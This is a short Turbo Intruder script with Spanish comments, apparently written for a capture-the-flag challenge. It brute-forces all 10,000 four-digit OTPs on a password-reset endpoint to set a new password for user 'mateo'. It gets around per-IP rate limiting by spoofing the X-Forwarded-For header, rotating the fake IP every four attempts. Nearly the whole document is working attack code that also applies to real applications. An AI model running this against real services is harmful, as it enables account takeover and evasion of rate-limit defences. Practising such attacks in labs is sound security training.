# Turbo Intruder - Fuerza bruta del OTP de 4 dígitos rotando X-Forwarded-For (reto rl-otp-xff)
# 1) En Burp, envía a Turbo Intruder la petición:
#    POST /api/v1/auth/otp/verify
#    Content-Type: application/json
#    X-Forwarded-For: %s
#
#    {"username":"mateo","otp":"%s","newPassword":"Mateo12345!"}
# 2) Pega este script. Los dos %s se rellenan en orden: (IP, OTP).
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=20,
                           requestsPerConnection=100,
                           pipeline=False)
    for i in range(10000):
        otp = str(i).zfill(4)
        # Cambiamos de "IP" cada 4 intentos (el límite es 5 por IP)
        ip = '10.66.%d.%d' % ((i // 4) // 250, (i // 4) % 250)
        engine.queue(target.req, [ip, otp])

def handleResponse(req, interesting):
    if req.status == 200 or 'flag' in req.response:
        table.add(req)
